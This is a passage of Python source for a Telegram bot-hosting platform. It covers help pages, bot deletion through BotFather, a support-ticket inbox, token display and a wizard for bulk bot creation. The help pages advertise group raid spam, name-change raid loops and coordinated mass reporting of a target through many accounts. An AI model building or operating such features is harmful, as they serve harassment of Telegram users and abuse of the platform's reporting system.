                    "**AI:** `!aisetup`, `!aikey`, `!aiprovider`, `!aimodel`, `!aion`, `!aioff`, "
                    "`!aichat on/off`, `!aiprompt`, `!aiclear`.\n"
                    "`!tr <language>` naturally translates a replied message; `!trauto` enables live translation."
                ),
                (
                    "👤 USERBOT GUIDE · 4/4",
                    "**Media / utility:**\n"
                    "`!st` converts replied text or photos into stickers. `!instalink on/off` controls Instagram conversion.\n"
                    "`!find <song>` / `!play <song>` downloads a song; `!show%` displays progress.\n"
                    "`!rep` reports a target; `!rep -a` reports through hosted bots and userbot accounts.\n\n"
                    "**Flags:** `-r` targets the replied message; `-u` runs the command through the userbot only.\n"
                    "Delay values use seconds. The default is zero for maximum speed; Telegram flood limits are still respected when required.\n\n"
                    "For complete command syntax, use `h!command`."
                ),
        ]
        hosted_pages = [
                (
                    "🤖 HOSTED BOT GUIDE · 1/4",
                    "Hosted bots accept `/`, `.`, `!`, and `?` prefixes.\n\n"
                    "**Initial Setup:** Add the bot to a group, grant the required admin permissions, then run `!help`.\n"
                    "Use `-b @bot1,@bot2` to target selected hosted bots for one command.\n\n"
                    "**Flags:** `-r` reply target, `-d` command delete, `-q` output DM, "
                    "`-t 5m` reply auto-delete (`s/m/h/d`)।\n"
                    "**Speed:** there is no artificial delay by default. `!delay <seconds>` changes the delay for that hosted bot/owner; Telegram flood waits are always respected."
                ),
                (
                    "🤖 HOSTED BOT GUIDE · 2/4",
                    "**NC commands:** `!nc1`–`!nc4`, `!nc5`, `!knc`, `!anc`, `!fnc`, `!emonc`, "
                    "`!ncheart`, `!ncflag`, `!dotzkeng`, `!nccurly`, `!timenc`, `!flowernc`, "
                    "`!namenc`, `!wizard`, `!whitenc`, `!blacknc`, `!flagemo`, `!firenc`, `!hotnc`, "
                    "`!waternc`, `!lavanc`, `!hellnc`, `!symbolnc`, `!gamenc`, `!toolnc`, `!loopnc`, "
                    "`!carnc`, `!handnc`, `!humannc`, `!moonnc`, `!kissnc`, `!foodnc`, `!animalnc`।\n\n"
                    "**Language NC:** `!hindinc`, `!urdunc`, `!engnc`, `!bengalnc`, `!biharinc`, "
                    "`!chinesenc`, `!goodncraid`, `!mync`।\n"
                    "`!stopnc` stops all NC loops."
                ),
                (
                    "🤖 HOSTED BOT GUIDE · 3/4",
                    "**Spam / media:** `!spam1`–`!spam4`, `!myspam`, `!raidspam`, `!stopraidspam`, "
                    "`!picspam`, `!stoppicspam`, `!slide1`, `!slide2`, `!slide3`।\n"
                    "`!gc`, `!stopgc`, `!savephoto`, `!listphotos`, `!clearphotos`, `!startphoto`, "
                    "`!stopphoto` controls the photo tools.\n\n"
                    "**Moderation:** `!del`, `!delme`, `!purge`, `!deluser`, `!delall`, "
                    "`!deleteallhistory`, `!ban`, `!unban`, `!mute`, `!unmute`, `!warn`, "
                    "`!kick`, `!promote`, `!demote`, `!admin`, `!setwarnlimit`।\n"
                    "`!react`, `!reactall`, and `!reactuser` manage reactions."
                ),
                (
                    "🤖 HOSTED BOT GUIDE · 4/4",
                    "**Control / utility:** `!stopall`, `!botstatus`, `!uptime`, `!stats`, `!ping`, "
                    "`!delay`, `!godmode`, `!autoreply`, `!ai`, `!hi`, `!bye`।\n"
                    "`!blocknc`, `!gcnclock`, and `!gcncunlock` are protection controls.\n"
                    "`!admin`, `!checkadmin`, `!leaveall`, `!addsudo`, `!delsudo`, and `!sudos` are owner controls.\n\n"
                    "`!tr <language>` translates a replied message and `!st` creates a sticker from replied text or photos.\n"
                    "Run `!help` on the hosted bot for command-specific help."
                ),
        ]
        pages = userbot_pages if kind == "ub" else hosted_pages
        page = max(0, min(page, len(pages) - 1))
        title, body = pages[page]
        buttons = []
        nav = []
        if page > 0:
                nav.append(InlineKeyboardButton("◀️ Previous",
                                                callback_data=f"guide:{kind}:{page - 1}"))
        if page < len(pages) - 1:
                nav.append(InlineKeyboardButton("Next ▶️",
                                                callback_data=f"guide:{kind}:{page + 1}"))
        if nav:
                buttons.append(nav)
        buttons.append([InlineKeyboardButton("↩️ Help Centre",
                                                 callback_data="helpcentre"),
                            InlineKeyboardButton("🏠 Home",
                                                 callback_data="home")])
        await self._callback_reply(query, self._quote_html(f"{title}\n\n{body}"),
                                   parse_mode="HTML",
                                   reply_markup=InlineKeyboardMarkup(buttons))
        return
    async def _perform_delete(self, uid: int, ref: str, query: object):
        """Unhost the bot, then best-effort delete it via BotFather."""
        if self.host is None:
            await self._callback_reply(query, "❌ Bot hosting is unavailable.",
                                       reply_markup=self._home_only_kb())
            return
        admin = self._is_owner_admin(uid)
        found = self.host.find_bot(ref)
        if found is None:
            await self._callback_reply(
                query, f"❌ `{ref}` is no longer hosted.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("🏠 Home", callback_data="home")]]))
            return
        token, app = found
        owner = self.host.owner_for_token(token)
        if owner != uid and not admin:
            await self._callback_reply(
                query, f"🔐 `{ref}` is not your bot.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("◀️ Back", callback_data="mybots"),
                    InlineKeyboardButton("🏠 Home", callback_data="home")]]))
            return
        uname = getattr(getattr(app, "bot", None), "username", None)
        ok, msg = await self.host.unhost_bot(
            uid, ref, actor_is_admin=admin)
        await self._callback_reply(
            query, ("🗑️ " if ok else "❌ ") + msg, parse_mode="Markdown")
        if ok:
            await self._send_mybots_dash(uid, query=query)
        if ok and uname and owner is not None:
            asyncio.create_task(
                self._run_bot_delete(owner, uname, query.message.chat_id))

    async def _run_bot_delete(self, owner: int, uname: str, chat_id):
        """Best-effort permanent deletion through the OWNER's userbot."""
        inst = self.manager.get_instance(owner)
        client = getattr(inst, "client", None) \
            if inst is not None and inst.status == STATUS_ONLINE else None
        if client is None:
            await self._create_dm(chat_id,
                f"⚠️ `@{uname}`: owner's userbot is offline — not deleted on "
                "Telegram, only removed from the platform. Grab the token "
                f"via `/token @{uname}` and delete it manually at @BotFather.",
                parse_mode="Markdown")
            return
        try:
            await BotDeleter(client).delete_bot(uname)
            await self._create_dm(chat_id,
                f"✅ `@{uname}` also permanently deleted from Telegram "
                "(@BotFather).", parse_mode="Markdown")
        except NotBotOwner:
            await self._create_dm(chat_id,
                f"⚠️ `@{uname}` this account is not that bot's owner — "
                "Telegram deletion skipped, only unhosted.",
                parse_mode="Markdown")
        except BotCreatorError as e:
            await self._create_dm(chat_id,
                f"⚠️ `@{uname}` Telegram deletion was not confirmed "
                f"({e}).", parse_mode="Markdown")
        except Exception as e:
            logger.warning("bot delete failed for @%s: %s", uname,
                           sanitize(str(e))[:100])
            await self._create_dm(chat_id,
                f"⚠️ `@{uname}` error during Telegram deletion — save the "
                "token and delete it manually at @BotFather.",
                parse_mode="Markdown")

    # ------------------------------------------------------------------ #
    # support tickets — admin inbox (/tickets, /ticket <id>)
    # ------------------------------------------------------------------ #
    async def _cmd_tickets(self, update: Update,
                           context: ContextTypes.DEFAULT_TYPE):
        uid = self._user_id(update)
        if not self._is_owner_admin(uid):
            await self._reply(update, "🔐 Owner only.")
            return
        f, page = self._parse_ticket_filters(self._cmd_args(update, context),
                                             uid)
        await self._send_ticket_list(uid, f, page, update=update)

    def _parse_ticket_filters(self, args, uid) -> tuple:
        """Parse /tickets args into (filters dict, page)."""
        f = {}
        page = 1
        i = 0
        while i < len(args):
            a = str(args[i]).lower()
            if a in ("urgent", "high", "normal"):
                f["priority"] = a
            elif a == "unassigned":
                f["unassigned"] = True
            elif a in ("mine", "assigned"):
                f["assigned"] = uid
            elif a == "all":
                f = {}
            elif a == "page" and i + 1 < len(args) \
                    and str(args[i + 1]).isdigit():
                page = max(1, int(args[i + 1]))
                i += 1
            i += 1
        return f, page

    def _ticket_label(self, t) -> str:
        """Display id like SOS-1908-2 (day-month + row id).

        Works for dict rows, sqlite3.Row rows and bare ids.
        """
        tid = t
        raw = None
        try:
            tid = t["id"]
            raw = t["created_at"]
        except (KeyError, TypeError, IndexError):
            pass
        stamp = None
        if raw:
            for fmt in ("%Y-%m-%dT%H:%M:%S.%f", "%Y-%m-%dT%H:%M:%S",
                        "%Y-%m-%d %H:%M:%S.%f", "%Y-%m-%d %H:%M:%S"):
                try:
                    stamp = datetime.strptime(str(raw), fmt)
                    break
                except (ValueError, TypeError):
                    continue
        if stamp is None:
            stamp = datetime.now()
        return f"SOS-{stamp:%d%m}-{tid}"

    def _cat_label(self, t) -> str:
        return dict(TICKET_CATEGORIES).get(t["category"], t["category"])

    def _prio_icon(self, t) -> str:
        return {"urgent": "🔴", "high": "🟠",
                "normal": "🟢"}.get(t["priority"], "⚪")

    def _kind_label(self, t) -> str:
        return {"ask": "❓ Question",
                "support": "📞 Support",
                "appeal": "⚖️ Ban appeal"}.get(t["kind"], t["kind"])

    def _ticket_person(self, t, for_user: bool = False) -> str:
        """Identity line: @username when available, otherwise the user id."""
        try:
            ctx = json.loads(t["context"] or "{}")
        except (json.JSONDecodeError, TypeError):
            ctx = {}
        uname = ctx.get("username")
        if for_user:
            if uname:
                return f"👤 @{uname} (you)"
            return f"👤 User `{t['user_id']}`"
        if uname:
            return f"👤 From: @{uname} (`{t['user_id']}`)"
        return f"👤 From: `{t['user_id']}`"

    def _ticket_filter_code(self, f: dict) -> str:
        if f.get("priority") == "urgent":
            return "urgent"
        if f.get("unassigned"):
            return "unassigned"
        if f.get("assigned"):
            return "mine"
        return ""

    def _ticket_filter_from_code(self, code: str, uid: int) -> dict:
        if code == "urgent":
            return {"priority": "urgent"}
        if code == "unassigned":
            return {"unassigned": True}
        if code == "mine":
            return {"assigned": uid}
        return {}

    def _ticket_page(self, f: dict, page: int) -> tuple:
        total = self.db.count_open_tickets(f)
        pages = max(1, (total + TICKET_PAGE_SIZE - 1) // TICKET_PAGE_SIZE)
        page = min(max(1, page), pages)
        rows = self.db.open_tickets(limit=TICKET_PAGE_SIZE,
                                    offset=(page - 1) * TICKET_PAGE_SIZE,
                                    filters=f)
        return rows, total, pages, page

    def _ticket_list_text(self, rows, total: int, page: int, pages: int,
                          f: dict) -> str:
        code = self._ticket_filter_code(f)
        flabel = {"urgent": "🔴 urgent", "unassigned": "✋ unassigned",
                  "mine": "🙋 assigned to me"}.get(code, "all")
        urgent = self.db.count_open_tickets({"priority": "urgent"})
        unassigned = self.db.count_open_tickets({"unassigned": True})
        lines = [
            f"🎟️ **Open Support Cases** · page {page}/{pages}",
            f"`Open: {total} · 🔴 Urgent: {urgent} · ✋ Unassigned: "
            f"{unassigned}`",
            f"Filter: {flabel}",
            "",
        ]
        for t in rows:
            prio = self._prio_icon(t)
            esc = " ⚠️" if t["escalated"] else ""
            un = " ✋" if not t["assigned"] else ""
            lines.append(f"{prio} `{self._ticket_label(t)}` · "
                         f"{self._cat_label(t)} · "
                         f"`{(t['created_at'] or '')[:16]}`{esc}{un}")
            lines.append(f"   {t['message'][:60]}")
        lines += ["", "Tap a case for details, or `/ticket <id>`"]
        return "\n".join(lines)

    def _ticket_list_kb(self, rows, total: int, page: int, pages: int,
                        f: dict) -> InlineKeyboardMarkup:
        code = self._ticket_filter_code(f)
        kb = [[InlineKeyboardButton(
            f"{self._ticket_label(t)} · {self._cat_label(t)}",
            callback_data=f"ticket_view:{t['id']}")] for t in rows]
        nav = []
        if page > 1:
            nav.append(InlineKeyboardButton(
                "◀️ Prev", callback_data=f"tlist:{code}:{page - 1}"))
        nav.append(InlineKeyboardButton(
            "🔄", callback_data=f"tlist:{code}:{page}"))
        if page < pages:
            nav.append(InlineKeyboardButton(
                "Next ▶️", callback_data=f"tlist:{code}:{page + 1}"))
        kb.append(nav)
        kb.append([
            InlineKeyboardButton("🔴 Urgent",
                                 callback_data="tlist:urgent:1"),
            InlineKeyboardButton("✋ Unassigned",
                                 callback_data="tlist:unassigned:1"),
            InlineKeyboardButton("🙋 Mine", callback_data="tlist:mine:1"),
            InlineKeyboardButton("All", callback_data="tlist::1"),
        ])
        return InlineKeyboardMarkup(kb)

    async def _send_ticket_list(self, uid: int, f: dict, page: int,
                            update=None, query=None):
        rows, total, pages, page = self._ticket_page(f, page)
        if total == 0:
            kb = InlineKeyboardMarkup([[
                InlineKeyboardButton("🔄 Refresh", callback_data="tlist::1")]])
            text = ("✅ **No open support cases.**\n\n"
                    "New cases appear here automatically.")
            if query is not None:
                await self._callback_reply(query, text,
                                           parse_mode="Markdown",
                                           reply_markup=kb)
            else:
                await self._reply(update, text, parse_mode="Markdown",
                                  reply_markup=kb)
            return
        text = self._ticket_list_text(rows, total, page, pages, f)
        kb = self._ticket_list_kb(rows, total, page, pages, f)
        if query is not None:
            qcid = getattr(query.message, "chat_id", None)
            qmid = getattr(query.message, "message_id", None)
            bot = self._initialized_bot()
            if qcid is not None and qmid is not None and bot is not None:
                try:
                    await bot.edit_message_text(
                        text, chat_id=qcid, message_id=qmid,
                        parse_mode="Markdown",
                        link_preview_options=LinkPreviewOptions(
                            is_disabled=True),
                        reply_markup=kb)
                    sent = query.message
                except Exception:
                    sent = await self._callback_reply(
                        query, text, parse_mode="Markdown",
                        reply_markup=kb)
            else:
                sent = await self._callback_reply(
                    query, text, parse_mode="Markdown",
                    reply_markup=kb)
        else:
            sent = self._reply(update, text, parse_mode="Markdown",
                               reply_markup=kb)
            sent = await self._resolve_sent(sent)
        mid = getattr(sent, "message_id", None)
        cid = getattr(sent, "chat_id", None)
        if cid is not None and mid is not None:
            self._tlist_msgs[uid] = (cid, mid)

    async def _cmd_ticket(self, update: Update,
                          context: ContextTypes.DEFAULT_TYPE):
        uid = self._user_id(update)
        if not self._is_owner_admin(uid):
            await self._reply(update, "🔐 Owner only.")
            return
        args = self._cmd_args(update, context)
        if not args or not args[0].lstrip("#").isdigit():
            await self._reply(update,
                "📌 ᴜsᴀɢᴇ: `/ticket <id>` — see `!tickets` for open tickets.",
                parse_mode="Markdown")
            return
        t = self.db.get_ticket(int(args[0].lstrip("#")))
        if t is None:
            await self._reply(update, "❌ Support case not found.")
            return
        await self._reply(update, self._ticket_detail_text(t),
                          parse_mode="Markdown",
                          reply_markup=self._ticket_kb(t["id"]))

    def _user_cases_list(self, uid: int) -> str:
        cases = self.db.user_tickets(uid)
        if not cases:
            return (f"🎟️ {font3('YOUR SUPPORT CASES')}\n\n"
                    "You haven't opened any support case yet.\n\n"
                    "Need help? Tap below to open a new request.")
        lines = [
            f"🎟️ {font3('YOUR SUPPORT CASES')}",
            "",
            "Here are your support cases — tap one to open it:",
            "",
        ]
        for t in cases:
            prio = {"urgent": "🔴", "high": "🟠",
                    "normal": "🟢"}.get(t["priority"], "⚪")
            status = {"open": "🟡 Open", "closed": "✅ Closed",
                      "escalated": "🚨 Escalated"}.get(
                          t["status"], t["status"])
            esc = " ⚠️" if t["escalated"] else ""
            lines.append(f"{prio} `{self._ticket_label(t)}` · "
                         f"{dict(TICKET_CATEGORIES).get(t['category'], t['category'])}"
                         f" · {status}{esc}")
            lines.append(f"   {t['message'][:50]}")
        return "\n".join(lines)

    def _user_cases_kb(self, uid: int) -> InlineKeyboardMarkup:
        cases = self.db.user_tickets(uid)
        if not cases:
            return InlineKeyboardMarkup([
                [InlineKeyboardButton("🆕 New request",
                                      callback_data="ask"),
                 InlineKeyboardButton("🏠 Home", callback_data="home")]])
        rows = []
        for t in cases:
            label = self._ticket_label(t)
            status = "✅" if t["status"] == "closed" else (
                "🚨" if t["escalated"] else "🟡")
            rows.append([InlineKeyboardButton(
                f"{status} {label}",
                callback_data=f"myview:{t['id']}")])
        rows.append([InlineKeyboardButton("🆕 New request",
                                          callback_data="ask"),
                     InlineKeyboardButton("🏠 Home", callback_data="home")])
        return InlineKeyboardMarkup(rows)

    def _user_case_view(self, t) -> str:
        label = self._ticket_label(t)
        prio = {"urgent": "🔴", "high": "🟠",
                "normal": "🟢"}.get(t["priority"], "⚪")
        status = {"open": "Open", "closed": "Closed",
                  "escalated": "Escalated"}.get(t["status"], t["status"])
        esc = " · ⚠️ escalated" if t["escalated"] else ""
        lines = [
            f"🎟️ {font3(f'SUPPORT CASE {label}')}{esc}",
            "",
            self._ticket_person(t, for_user=True),
            f"{prio} Priority: `{t['priority']}` · Status: `{status}`",
            f"📂 Category: {dict(TICKET_CATEGORIES).get(t['category'], t['category'])}",
            f"🕐 Opened: `{(t['created_at'] or '')[:16]}`",
            "",
            f"💬 @{t['message']}",
        ]
        try:
            replies = json.loads(t["replies"] or "[]")
        except (json.JSONDecodeError, TypeError):
            replies = []
        if replies:
            lines += ["", "📨 **Our replies**"]
            for r in replies[-3:]:
                lines.append(f"• {r.get('text', '')}")
        if t["status"] == "closed":
            lines += ["", "✅ This support case was closed by our team."]
        return "\n".join(lines)

    def _user_case_kb(self, t) -> InlineKeyboardMarkup:
        rows = []
        if t["status"] in ("open", "escalated"):
            rows.append([InlineKeyboardButton(
                "✍️ Add reply", callback_data=f"myreply:{t['id']}")])
        rows.append([InlineKeyboardButton(
            "⬅️ Back to cases", callback_data="mytickets"),
            InlineKeyboardButton("🏠 Home", callback_data="home")])
        return InlineKeyboardMarkup(rows)

    async def _cmd_support_cases(self, update: Update,
                                 context: ContextTypes.DEFAULT_TYPE):
        uid = self._user_id(update)
        if not self.db.user_tickets(uid):
            await self._reply(update,
                "❌ You haven't opened any support case yet.\n\n"
                "Tap the button to ask a question — a support case is "
                "created automatically when you contact support.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("📞 Ask a Question",
                                         callback_data="ask")]]))
            return
        await self._reply(update, self._user_cases_list(uid),
                          parse_mode="Markdown",
                          reply_markup=self._user_cases_kb(uid))

    def _ask_kb(self) -> InlineKeyboardMarkup:
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("🔑 How to get API ID",
                                  callback_data="help_api_id")],
            [InlineKeyboardButton("🔁 Why do codes expire?",
                                  callback_data="help_expiry")],
            [InlineKeyboardButton("🔐 2FA / password help",
                                  callback_data="help_2fa")],
            [InlineKeyboardButton("❓ Something else",
                                  callback_data="ask_more")],
            [InlineKeyboardButton("🏠 Home", callback_data="home")],
        ])

    async def _cmd_ask(self, update: Update,
                       context: ContextTypes.DEFAULT_TYPE):
        await self._reply(update, ASK_MENU_TEXT, parse_mode="Markdown",
                          reply_markup=self._ask_kb())

    # ------------------------------------------------------------------ #
    # bot hosting for tenants — /clone (BotFather wizard), /host <token>,
    # /mirror, raw-token auto-detect, /token <bot>
    # ------------------------------------------------------------------ #
    async def _clone_for(self, update: Update, token: str):
        uid = update.effective_user.id
        if self.host is None:
            await self._reply(update, "❌ Bot hosting is not available.")
            return False
        if is_platform_owner(self.db, uid):
            await self._reply(update,
                "👑 **Owner** — verifying your bot token…")
        elif tier(self.db, uid) == TIER_TRIAL:
            left = trial_days_left(self.db, uid)
            await self._reply(update,
                f"🟢 **Free trial active** ({left}d left) — "
                "verifying your bot token…")
        elif tier(self.db, uid) == TIER_NONE:
            self.pending_gate[uid] = "clone"
            self.pending_token[uid] = token
            await self._trial_offer(update, uid, "clone")
            return False
        else:
            await self._reply(update,
                "⭐ **Premium** — verifying your bot token…")
        ok, msg, _bot = await self.host.clone_bot(token, uid)
        if ok:
            await self._reply(update,
                f"🧬 {msg} and now hosted on SUPREME.\n\n"
                f"Use `/start` on it and control it directly.",
                parse_mode="Markdown")
        else:
            await self._reply(update, f"❌ {msg}")
        return ok

    async def _cmd_host(self, update: Update,
                        context: ContextTypes.DEFAULT_TYPE):
        if getattr(update.effective_chat, "type", None) != ChatType.PRIVATE:
            await self._reply(update,
                "🔒 ꜱᴇɴᴅ ᴍᴇ ʏᴏᴜʀ ʙᴏᴛ ᴛᴏᴋᴇɴ ɪɴ ᴅᴍ:\n"
                "`/host <ʙᴏᴛ_ᴛᴏᴋᴇɴ>`\n\n"
                "ᴏʀ ᴊᴜꜱᴛ ᴘᴀꜱᴛᴇ ᴛʜᴇ ᴛᴏᴋᴇɴ ᴀɴᴅ ꜱᴇɴᴅ — ɪ ᴡɪʟʟ "
                "ʜᴏꜱᴛ ɪᴛ ꜰᴏʀ ʏᴏᴜ ᴀᴜᴛᴏᴍᴀᴛɪᴄᴀʟʟʏ.",
                parse_mode="Markdown")
            return
        args = self._cmd_args(update, context)
        if not args:
            await self._reply(update,
                "🧬 **Bot hosting**\n\n"
                "Send your bot token from @BotFather:\n"
                "• `/host <ʙᴏᴛ_ᴛᴏᴋᴇɴ>`\n"
                "• or just paste the token directly and send.\n\n"
                "Want to create new bots? Use the @BotFather wizard.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🤖 Open BotFather Wizard",
                                          callback_data="clone")],
                    [InlineKeyboardButton("🏠 Home", callback_data="home")],
                ]))
            return
        token = " ".join(args).strip().split()[0]
        if not looks_like_token(token):
            await self._reply(update,
                "❌ That does not look like a bot token.\n"
                "It looks like: `1234567890:AA...35-characters...`",
                parse_mode="Markdown")
            return
        await self._clone_for(update, token)

    async def _cmd_token(self, update: Update,
                         context: ContextTypes.DEFAULT_TYPE):
        uid = self._user_id(update)
        if self.host is None:
            await self._reply(update, "❌ Bot hosting is not available.")
            return
        args = self._cmd_args(update, context)
        if not args:
            await self._reply(update,
                "🔑 ᴜsᴀɢᴇ: `!token <bot_id | @username>`\n\n"
                "View your bots: `!mybots`",
                parse_mode="Markdown")
            return
        found = self.host.find_bot(args[0])
        if found is None:
            await self._reply(update,
                f"❌ No hosted bot matches `{args[0]}` — send its numeric ID, "
                "@username or the full token.",
                parse_mode="Markdown")
            return
        token, _app = found
        owner = self.host.owner_for_token(token)
        if owner != uid and not self._is_owner_admin(uid):
            await self._reply(update,
                "🔐 This bot is not yours — only its owner can view the token.",
                parse_mode="Markdown")
            return
        uname = core.safe_bot_username(_app.bot)
        label = f"@{uname}" if uname \
            else str(core.safe_bot_id(_app.bot) or "?")
        await self._reply(update,
            f"🔑 **{label}** token — send it in a private chat:\n\n`{token}`",
            parse_mode="Markdown")

    # ------------------------------------------------------------------ #
    # /clone — BotFather-style bot factory on the user's OWN userbot
    # ------------------------------------------------------------------ #
    async def _cmd_clone(self, update: Update,
                         context: ContextTypes.DEFAULT_TYPE):
        if getattr(update.effective_chat, "type", None) != ChatType.PRIVATE:
            await self._reply(update,
                "🔒 ᴜsᴇ `/clone` ɪɴ ᴘʀɪᴠᴀᴛᴇ ᴅᴍ — ɴᴇᴡ ʙᴏᴛꜱ ᴀʀᴇ "
                "ᴄʀᴇᴀᴛᴇᴅ ᴛʜʀᴏᴜɢʜ @BotFather.",
                parse_mode="Markdown")
            return
        args = self._cmd_args(update, context)
        if args:
            token = " ".join(args).strip().split()[0]
            if looks_like_token(token):
                await self._clone_for(update, token)
                return
        if self.host is None:
            await self._reply(update, "❌ Bot hosting is not available.")
            return
        uid = update.effective_user.id
        if tier(self.db, uid) != TIER_PREMIUM:
            await self._reply(update,
                "⭐ **Bot creation is Premium-only.**\n\n"
                "This @BotFather wizard creates bots from your own account — "
                "upgrade and try again.",
                parse_mode="Markdown")
            return
        owner = self._account_owner_for(uid) or uid
        inst = self.manager.get_instance(owner) if owner else None
        if inst is None or inst.status != STATUS_ONLINE \
                or getattr(inst, "client", None) is None:
            await self._reply(update,
                "🤖 **Your userbot must be online** — bots are created from "
                "your own account, so that account's userbot needs to be "
                "online.\n\n"
                "Turn it on below, or link your account first (the owner "
                "account is never used).",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("▶️ Start my userbot",
                                          callback_data="startub",
                                          style="success"),
                     InlineKeyboardButton("🔑 Connect Account",
                                          callback_data="connect")],
                    [InlineKeyboardButton("🏠 Home", callback_data="home")],
                ]))
            return
        self.bot_create[uid] = {
            "chat": update.effective_chat.id,
            "owner": owner,
            "inst": inst,
            "mode": None,
            "base": None,
            "name": None,
            "count": 0,
            "style": None,
            "letter": None,
            "custom": [],
            "step": "base",
            "started": time.time(),
        }
        await self._reply(update,
            "🧬 **Bot factory** (via @BotFather on your account)\n\n"
            "Send a base username (without `@`) — the first bot keeps this "
            "name exactly; the rest get auto suffixes.\n\n"
            "Or send **`custom`** to provide each username yourself.\n\n"
            "Send `cancel` to abort.",
            parse_mode="Markdown")

    async def _on_create_text(self, update: Update,
                              context: ContextTypes.DEFAULT_TYPE):
        """Advance the /clone wizard one step per plain-text DM."""
        uid = update.effective_user.id
        st = self.bot_create.get(uid)
        if st is None:
            return
        text = (update.message.text or "").strip()
        low = text.lower().lstrip("/!").strip()
        if low == "cancel":
            self.bot_create.pop(uid, None)
            await self._reply(update,
                "❎ **Wizard cancelled.**\n\n"
                "Ready when you are — start a fresh clone or head home:",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🤖 Clone a Bot (BotFather)",
                                          callback_data="clone")],
                    [InlineKeyboardButton("🏠 Home", callback_data="home")],
                ]))
            return
        await self._reply(update, self._create_step(st, low, text),
                          parse_mode="Markdown")
        if st.get("step") == "ready":
            await self._begin_creation(update, uid, st)

    def _create_step(self, st: dict, low: str, raw: str) -> str:
        """Pure text handler for each wizard step (unit-testable)."""
        step = st.get("step")

        if step == "base":
            if low == "custom":
                st["mode"] = "custom"
                st["step"] = "count"
                return (f"🔢 **How many bots to create?** (max "
                        f"{BOT_CLONE_MAX}) — send a number only.")
            base = normalize_username(raw)
            if not base:
                return "❌ Could not parse that username — try again."
            st["mode"] = "base"
            st["base"] = base
            st["step"] = "count"
            return (f"🔢 **How many bots to create?** (max {BOT_CLONE_MAX}):"
                    f"\n\nBase: `{base}`\nFirst bot uses this name (no suffix).")

        if step == "count":
            if not low.isdigit():
                return f"❌ Send a number only ({1}-{BOT_CLONE_MAX})."
            n = int(low)
            if n < 1 or n > BOT_CLONE_MAX:
                return f"❌ Enter a number between {1} and {BOT_CLONE_MAX}."
            st["count"] = n
            st["step"] = "name"
            return ("✏️ **Enter the bot's display name** — this single name is "
                    "used for **every** bot at @BotFather (e.g. `MyBot "
                    "Assistant`).")

        if step == "name":
            name = " ".join(raw.split()).strip()
            if not name:
                return "❌ Name cannot be empty — send it again."
            st["name"] = name
            if st["mode"] == "custom":
                st["step"] = "custom"
                return (f"✏️ **Send username 1/{max(1, st.get('count', 1))}**"
                        " — one at a time. Invalid ones are auto-fixed with "
                        "`_`.")
            st["step"] = "style"
            return ("🎨 **Choose a suffix style:**\n\n"
                    "`1` – Numbers → `base1, base2, base3...`\n"
                    "`2` – Letters → `basea, baseb, basec...`\n"
                    "`3` – Repeating letter → `basex, basexx, basexxx...`\n\n"
                    "Reply with 1, 2 or 3.")

        if step == "style":
            style = {"1": "numbers", "numbers": "numbers",
                     "2": "letters", "letters": "letters",
                     "3": "repeat", "repeat": "repeat"}.get(low)
            if style is None:
                return "❌ Reply with 1, 2 or 3."
            st["style"] = style
            if style == "repeat":
                st["step"] = "letter"
                return ("🔤 **Which letter should repeat?** Send one "
                        "single letter (e.g. `x`).")
            st["step"] = "ready"
            return "⏳ Building checklist — 1 second..."

        if step == "letter":
            letter = re.sub(r"[^a-z]", "", low)
            if not letter:
                return "❌ Send one single letter (a-z)."
            st["letter"] = letter[0]
            st["step"] = "ready"
            return "⏳ Building checklist — 1 second..."

        if step == "custom":
            st.setdefault("custom", [])
            st["custom"].append(normalize_username(raw))
            got = len(st["custom"])
            total = max(1, st.get("count", got))
            if got >= total:
                st["step"] = "ready"
                return "⏳ Building checklist — 1 second..."
            return (f"✏️ **Send username {got + 1}/{total}** (or `done` to "
                    "start now).")

        if step == "ready":
            return "✅ Checklist ready — starting..."

        return "❌ Wizard state lost — `/cancel` then re-run `/clone`."

    async def _begin_creation(self, update: Update, uid: int, st: dict):
        """Build the final plan and fire the background BotFather worker."""
        self.bot_create.pop(uid, None)
        if st["mode"] == "custom":
            usernames = list(st.get("custom", []))
            st.setdefault("count", len(usernames))
        else:
            usernames = build_bot_usernames(st["base"], st["count"],
                                            st.get("style", "numbers"),
                                            st.get("letter", ""))
        if not usernames:
            await self._reply(update,
                "❌ No usernames available — re-run `/clone`.",
                parse_mode="Markdown")
            return
        plan = "\n".join(f"   {i + 1}. @{u}" for i, u in enumerate(usernames))
        bname = (st.get("name") or st.get("base") or usernames[0]).strip()
        await self._reply(update,
            "🚀 **Bot creation started!** Via @BotFather on your account:\n\n"
            f"Name: `{bname}`\n"
            f"{plan}\n\n"
            "Telegram rate-limits bot creation, so each bot is given a short "
            "gap and any cooldown is handled automatically. ~5–15s per bot; "
            "full summary at the end.",
            parse_mode="Markdown")
        loop = asyncio.get_running_loop()
        loop.create_task(self._run_bot_creation(st, usernames))

    async def _create_dm(self, chat_id, text: str, parse_mode="Markdown"):
        bot = self._initialized_bot()
        if bot is not None and chat_id:
            try:
                text = self._fancy_text(text)
                await bot.send_message(chat_id, text, parse_mode=parse_mode)
            except Exception as e:
                logger.debug("clone progress dm failed: %s",
                             sanitize(str(e))[:80])

    async def _create_one(self, creator, st: dict, name: str,
                          username: str):
        """Create one bot via @BotFather then host it.

        Returns (info_dict or None, status) where status is one of
        "created", "unhosted", "taken", "error:<why>", "limit:<why>".
        """
        try:
            token = await creator.create_bot(name, username)
        except UsernameTaken:
            return None, "taken"
        except BotsLimitReached as e:
            return None, "limit:" + str(e)
        except BotCreatorError as e:
            return None, "error:" + str(e)
        except Exception as e:
            logger.warning("bot creation failed at @%s: %s", username,
                           sanitize(str(e))[:120])
            return None, "error:" + type(e).__name__
        ok, msg, _bot = await self.host.clone_bot(token, st["owner"])
        if not ok:
            # hosting is compulsory — one fresh retry before giving up
            await asyncio.sleep(3.0)
            ok, msg, _bot = await self.host.clone_bot(token, st["owner"])
        if not ok:
            return {"username": username, "token": token,
                    "hosted": False, "note": msg}, "unhosted"
        return {"username": username, "token": token, "hosted": True}, \
            "created"

